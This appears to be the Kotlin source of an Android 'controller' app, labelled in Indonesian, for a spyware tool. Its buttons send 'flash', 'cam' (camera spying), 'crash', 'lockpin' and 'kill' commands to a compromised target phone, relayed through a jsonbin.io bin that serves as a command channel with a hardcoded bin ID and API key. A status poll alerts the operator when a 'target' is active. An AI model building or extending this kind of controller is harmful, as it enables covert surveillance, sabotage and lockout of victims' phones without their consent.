package com.vero.controller

import android.app.Activity
import android.app.NotificationChannel
import android.app.NotificationManager
import android.os.Build
import android.os.Bundle
import android.widget.*
import androidx.core.app.NotificationCompat
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL

class MainActivity : Activity() {

    private val BIN_ID = "6b24a6e71b791d55a1fbf9f6"
    private val API_KEY = "\$2a\$10\$NRMF1L4/BtIcRn7Cfvf3xuGGn.dThmXTVJUoRjBTKx5qJzqh8LThy"
    private var targetActive = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val ll = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(40, 40, 40, 40)
            setBackgroundColor(0xFF0D1117.toInt())
        }

        val title = TextView(this).apply {
            text = "XYSNDERS CONTROL"
            textSize = 22f
            setTextColor(0xFF25D366.toInt())
        }

        val statusText = TextView(this).apply {
            text = "Menunggu target..."
            textSize = 16f
            setTextColor(0xFFFFAA00.toInt())
        }

        val btnFlash = Button(this).apply {
            text = "FLASH"
            setOnClickListener { sendCmd("flash") }
        }
        val btnCam = Button(this).apply {
            text = "NGINTIP CAMERA"
            setOnClickListener { sendCmd("cam") }
        }
        val btnCrash = Button(this).apply {
            text = "CRASH HP"
            setOnClickListener { sendCmd("crash") }
        }
        val btnLock = Button(this).apply {
            text = "LOCKPIN"
            setOnClickListener { sendCmd("lockpin") }
        }
        val btnStop = Button(this).apply {
            text = "STOP ALL"
            setTextColor(0xFFEF4444.toInt())
            setOnClickListener { sendCmd("stop") }
        }
        val btnKill = Button(this).apply {
            text = "KILL SERVICE"
            setOnClickListener { sendCmd("kill") }
        }

        ll.addView(title)
        ll.addView(statusText)
        ll.addView(btnFlash)
        ll.addView(btnCam)
        ll.addView(btnCrash)
        ll.addView(btnLock)
        ll.addView(btnStop)
        ll.addView(btnKill)
        setContentView(ll)

        Thread {
            while (true) {
                try {
                    val url = URL("https://api.jsonbin.io/v3/b/$BIN_ID/latest")
                    val conn = url.openConnection() as HttpURLConnection
                    conn.connectTimeout = 10_000
                    conn.readTimeout = 10_000
                    conn.setRequestProperty("X-Master-Key", API_KEY)
                    val resp = conn.inputStream.bufferedReader().readText()
                    conn.disconnect()

                    val record = JSONObject(resp).getJSONObject("record")
                    val inner = if (record.has("record")) record.getJSONObject("record") else record
                    val status = inner.optString("status", "")

                    runOnUiThread {
                        if (status == "TARGET AKTIF" && !targetActive) {
                            targetActive = true
                            statusText.text = "Target Aktif"
                            statusText.setTextColor(0xFF25D366.toInt())
                            sendNotif("XYSNDERS SADAP HP", "Target terpasang dan aktif")
                        }
                    }
                } catch (_: Exception) {}
                Thread.sleep(3000)
            }
        }.start()
    }

    private fun sendCmd(cmd: String) {
        Thread {
            try {
                val url = URL("https://api.jsonbin.io/v3/b/$BIN_ID")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "PUT"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "application/json")
                conn.setRequestProperty("X-Master-Key", API_KEY)
                val body = JSONObject()
                    .put("status", "TARGET AKTIF")
                    .put("cmd", cmd)
                    .toString()
                conn.outputStream.write(body.toByteArray())
                conn.inputStream.close()
                conn.disconnect()
            } catch (_: Exception) {}
        }.start()
    }

    private fun sendNotif(title: String, body: String) {
        val chId = "ctrl"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val nm = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
            if (nm.getNotificationChannel(chId) == null) {
                nm.createNotificationChannel(
                    NotificationChannel(chId, "Control", NotificationManager.IMPORTANCE_HIGH)
                )
            }
        }
        val notif = NotificationCompat.Builder(this, chId)
            .setContentTitle(title)
            .setContentText(body)
            .setSmallIcon(android.R.drawable.ic_dialog_alert)
            .build()
        (getSystemService(NOTIFICATION_SERVICE) as NotificationManager).notify(1, notif)
    }
}
